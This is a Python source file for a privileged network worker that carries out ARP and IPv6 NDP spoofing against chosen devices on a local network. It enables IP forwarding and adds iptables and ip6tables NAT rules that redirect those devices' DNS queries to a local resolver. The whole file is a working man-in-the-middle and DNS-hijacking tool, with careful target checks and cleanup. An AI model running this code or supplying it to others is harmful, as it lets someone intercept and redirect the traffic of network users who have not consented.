"""Privileged, selected-target network worker. JSON lines on stdin/stdout."""

from __future__ import annotations

from collections import deque
from dataclasses import dataclass
import ipaddress
import json
import os
from pathlib import Path
import re
import select
import signal
import subprocess
import sys
from typing import Callable

from discovery import Device, Topology, discover_topology, scan_devices


MAC_RE = re.compile(r"(?:[0-9a-f]{2}:){5}[0-9a-f]{2}\Z", re.I)
DOMAIN_RE = re.compile(r"[a-z0-9](?:[a-z0-9.-]{0,251}[a-z0-9])?\Z", re.I)


@dataclass(frozen=True)
class NetworkPlan:
    topology: Topology
    targets: tuple[Device, ...]
    domain: str
    arp_commands: tuple[tuple[str, ...], ...]
    add_rules: tuple[tuple[str, ...], ...]
    ipv6_targets: tuple[str, ...]
    gateway_ipv6: str


def assert_topology_matches(displayed: Topology, current: Topology) -> None:
    if displayed != current:
        raise ValueError("topology changed since device selection; refresh before Start")


def validate_targets(topology: Topology, devices: list[Device]) -> None:
    network = ipaddress.IPv4Network(topology.network, strict=True)
    if not devices:
        raise ValueError("select at least one device")
    seen = set()
    for device in devices:
        if device.ipv4:
            address = ipaddress.IPv4Address(device.ipv4)
            if address not in network or device.ipv4 in (topology.gateway, topology.local_ipv4):
                raise ValueError(f"target outside selectable range: {device.ipv4}")
        elif not device.ipv6:
            raise ValueError("target has no IP address")
        if device.key in seen or not MAC_RE.fullmatch(device.mac):
            raise ValueError(f"invalid or repeated target: {device.key}")
        seen.add(device.key)
        if device.ipv6:
            ipv6 = ipaddress.IPv6Address(device.ipv6)
            if not ipv6.is_link_local:
                raise ValueError("IPv6 target must be a link-local address")


def build_network_plan(topology: Topology, devices: list[Device], domain: str,
                       gateway_ipv6: str = "") -> NetworkPlan:
    validate_targets(topology, devices)
    if not DOMAIN_RE.fullmatch(domain) or ".." in domain:
        raise ValueError("invalid domain")
    if any(device.ipv6 for device in devices):
        if not gateway_ipv6:
            raise ValueError("gateway IPv6 neighbor was not observed")
        if not ipaddress.IPv6Address(gateway_ipv6).is_link_local:
            raise ValueError("gateway IPv6 must be link-local")
    arp = []
    rules = []
    ipv6 = []
    for device in devices:
        if device.ipv4:
            arp.extend([
                ("arpspoof", "-i", topology.interface, "-t", device.ipv4, topology.gateway),
                ("arpspoof", "-i", topology.interface, "-t", topology.gateway, device.ipv4),
            ])
            for proto in ("udp", "tcp"):
                rules.append(("iptables", "-t", "nat", "-I", "PREROUTING", "1", "-i", topology.interface,
                              "-s", device.ipv4, "-p", proto, "--dport", "53", "-j", "REDIRECT", "--to-ports", "5353"))
        if device.ipv6:
            ipv6.append(device.ipv6)
            for proto in ("udp", "tcp"):
                rules.append(("ip6tables", "-t", "nat", "-I", "PREROUTING", "1", "-i", topology.interface,
                              "-m", "mac", "--mac-source", device.mac, "-p", proto, "--dport", "53",
                              "-j", "REDIRECT", "--to-ports", "5353"))
    return NetworkPlan(topology, tuple(devices), domain, tuple(arp), tuple(rules), tuple(ipv6), gateway_ipv6)


def _delete_rule(rule: tuple[str, ...]) -> list[str]:
    argv = list(rule)
    argv[3] = "-D"
    del argv[5]
    return argv


class NetworkSession:
    def __init__(self, run: Callable = subprocess.run, spawn: Callable = subprocess.Popen,
                 read_sysctl: Callable[[str], str] | None = None):
        self.run = run
        self.spawn = spawn
        self.read_sysctl = read_sysctl or (lambda key: Path("/proc/sys", key.replace(".", "/")).read_text().strip())
        self.saved_sysctls: dict[str, str] = {}
        self.rules: list[tuple[str, ...]] = []
        self.processes = []
        self.active = False
        self.cleanup_errors: list[str] = []

    def _set_sysctl(self, key: str, value: str) -> None:
        if key not in self.saved_sysctls:
            self.saved_sysctls[key] = self.read_sysctl(key)
        if self.saved_sysctls[key] != value:
            self.run(["sysctl", "-w", f"{key}={value}"], check=True, capture_output=True)

    def start(self, plan: NetworkPlan) -> None:
        if self.active or self.rules or self.processes:
            raise RuntimeError("session already active")
        try:
            self._set_sysctl("net.ipv4.ip_forward", "1")
            if plan.ipv6_targets:
                self._set_sysctl("net.ipv6.conf.all.forwarding", "1")
            for rule in plan.add_rules:
                self.run(list(rule), check=True, capture_output=True)
                self.rules.append(rule)
            for command in plan.arp_commands:
                self.processes.append(self.spawn(list(command), stdout=subprocess.DEVNULL,
                                                  stderr=subprocess.DEVNULL, start_new_session=True))
            if plan.ipv6_targets:
                targets = [part for device in plan.targets if device.ipv6
                           for part in (device.ipv6, device.mac)]
                self.processes.append(self.spawn([sys.executable, str(Path(__file__).with_name("ndp_worker.py")),
                    plan.topology.interface, plan.gateway_ipv6, *targets],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True))
            self.active = True
        except Exception:
            self.stop()
            raise

    def stop(self) -> None:
        self.cleanup_errors.clear()
        remaining_processes = []
        for process in reversed(self.processes):
            try:
                if process.poll() is None:
                    if isinstance(process, subprocess.Popen):
                        os.killpg(process.pid, signal.SIGTERM)
                    else:
                        process.terminate()
                    try:
                        process.wait(timeout=3)
                    except subprocess.TimeoutExpired:
                        if isinstance(process, subprocess.Popen):
                            os.killpg(process.pid, signal.SIGKILL)
                        else:
                            process.kill()
                        process.wait(timeout=3)
            except ProcessLookupError:
                pass
            except Exception as exc:
                self.cleanup_errors.append(f"process cleanup: {exc}")
                remaining_processes.append(process)
        self.processes = list(reversed(remaining_processes))
        remaining_rules = []
        for rule in reversed(self.rules):
            for attempt in range(2):
                try:
                    result = self.run(_delete_rule(rule), check=False, capture_output=True)
                    if getattr(result, "returncode", 0) != 0:
                        raise RuntimeError(f"rule delete returned {result.returncode}")
                    break
                except Exception as exc:
                    if attempt == 1:
                        self.cleanup_errors.append(f"rule cleanup: {exc}")
                        remaining_rules.append(rule)
        self.rules = list(reversed(remaining_rules))
        if not self.processes and not self.rules:
            for key, value in list(self.saved_sysctls.items()):
                try:
                    result = self.run(["sysctl", "-w", f"{key}={value}"], check=False, capture_output=True)
                    if getattr(result, "returncode", 0) != 0:
                        raise RuntimeError(f"sysctl restore returned {result.returncode}")
                    del self.saved_sysctls[key]
                except Exception as exc:
                    self.cleanup_errors.append(f"forwarding restore: {exc}")
        self.active = bool(self.processes or self.rules or self.saved_sysctls)

    def check_health(self) -> bool:
        if self.active and any(process.poll() is not None for process in self.processes):
            self.stop()
            return False
        return True


def _send(message: dict) -> None:
    sys.stdout.write(json.dumps(message, ensure_ascii=False) + "\n")
    sys.stdout.flush()


def main() -> int:
    if hasattr(__import__("os"), "geteuid") and __import__("os").geteuid() != 0:
        _send({"ok": False, "error": "root helper requires pkexec"})
        return 1
    session = NetworkSession()
    def shutdown(_signal, _frame):
        session.stop()
        raise SystemExit(0)
    signal.signal(signal.SIGTERM, shutdown)
    signal.signal(signal.SIGINT, shutdown)
    _send({"ok": True, "event": "ready"})
    input_buffer = b""
    pending_lines = deque()
    try:
        while True:
            if not session.check_health():
                _send({"ok": False, "error": "spoofing child exited; network settings restored"})
            if not pending_lines:
                readable, _, _ = select.select([sys.stdin.fileno()], [], [], 1.0)
                if not readable:
                    continue
                chunk = os.read(sys.stdin.fileno(), 65536)
                if not chunk:
                    break
                input_buffer += chunk
                while b"\n" in input_buffer:
                    line, input_buffer = input_buffer.split(b"\n", 1)
                    pending_lines.append(line)
            if not pending_lines:
                continue
            line = pending_lines.popleft()
            try:
                request = json.loads(line)
                command = request.get("command")
                if command == "status":
                    _send({"ok": True, "active": session.active})
                elif command == "stop":
                    session.stop()
                    if session.cleanup_errors:
                        _send({"ok": False, "active": session.active,
                               "error": "; ".join(session.cleanup_errors)})
                    else:
                        _send({"ok": True, "active": False})
                elif command in ("start", "replace"):
                    topology = discover_topology()
                    assert_topology_matches(Topology(**request["topology"]), topology)
                    requested = [Device(**item) for item in request["targets"]]
                    observed = {device.key: device for device in scan_devices(
                        topology, known_ipv6=tuple(device.ipv6 for device in requested if device.ipv6))}
                    for target in requested:
                        actual = observed.get(target.key)
                        if actual is None or actual.mac != target.mac or (target.ipv6 and target.ipv6 != actual.ipv6):
                            raise ValueError(f"target observation changed: {target.key}")
                    gateway_ipv6 = observed[topology.gateway].ipv6
                    plan = build_network_plan(topology, requested, request["domain"], gateway_ipv6)
                    if command == "replace":
                        session.stop()
                        if session.active:
                            raise RuntimeError("previous target cleanup did not finish")
                    session.start(plan)
                    _send({"ok": True, "active": True, "targets": len(plan.targets)})
                else:
                    raise ValueError("unknown command")
            except Exception as exc:
                details = "; ".join(session.cleanup_errors)
                _send({"ok": False, "active": session.active,
                       "error": str(exc) + (f"; cleanup: {details}" if details else "")})
    finally:
        session.stop()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
